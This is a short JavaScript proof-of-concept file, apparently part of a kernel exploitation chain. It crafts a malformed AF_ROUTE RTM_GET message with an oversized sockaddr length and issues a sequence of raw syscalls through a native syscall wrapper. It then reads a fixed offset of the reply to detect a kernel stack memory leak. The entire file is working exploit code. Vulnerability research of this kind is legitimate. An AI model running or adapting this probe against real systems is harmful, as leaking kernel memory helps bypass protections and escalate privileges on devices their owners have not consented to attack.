// WS3 RTM_GET stack-leak probe.
// chain: AF_ROUTE socket -> SO_* option -> RTM_GET write -> recvfrom -> close.
// The reply's RTA_AUTHOR record carries a 0xff sa_len; the leak is at
// reply[0x198] (high dword expected 0xffffffff if the kernel stack leaked).
function poc_run() {
  const msg = malloc(0x400);
  const reply = malloc(0x1000);
  const opt = malloc(16);
  write32(opt, 5);

  const MSG_LEN = 0x1f0;
  write16(msg + 0, MSG_LEN);   // rtm_msglen
  write8(msg + 2, 5);          // RTM_VERSION
  write8(msg + 3, 4);          // RTM_GET
  write32(msg + 12, 0x41);     // RTA_DST | RTA_AUTHOR
  write32(msg + 20, 0x1234);   // rtm_seq

  // RTA_DST sockaddr_in at 0x98, sa_len 0x58, 127.0.0.1
  write8(msg + 0x98, 0x58);
  write8(msg + 0x99, 2);       // AF_INET
  write32(msg + 0x9c, 0x0100007f);

  // RTA_AUTHOR sockaddr_in6 at 0xf0, sa_len 0xff
  write8(msg + 0xf0, 0xff);
  write8(msg + 0xf1, 28);      // AF_INET6

  globalThis.PROBE_OUTPUTS = [
    { tag: 'rtm_head', addr: reply, length: 16 },
    { tag: 'rtm_leak', addr: reply + 0x198, length: 8 },
  ];

  return [
    { rax: SYSCALL.socket, address: native_context.targets.syscall_wrapper, args: [17, 3, 0], tag: 'rtm_socket' },
    { rax: SYSCALL.setsockopt, address: native_context.targets.syscall_wrapper, args: [5, 0xffff, 0x20, opt, 16], tag: 'rtm_sockopt' },
    { rax: SYSCALL.write, address: native_context.targets.syscall_wrapper, args: [5, msg, MSG_LEN], tag: 'rtm_write' },
    { rax: SYSCALL.recvfrom, address: native_context.targets.syscall_wrapper, args: [5, reply, 0x1000, 0x80, 0, 0], tag: 'rtm_recv' },
    { rax: SYSCALL.close, address: native_context.targets.syscall_wrapper, args: [5], tag: 'rtm_close' },
  ];
}
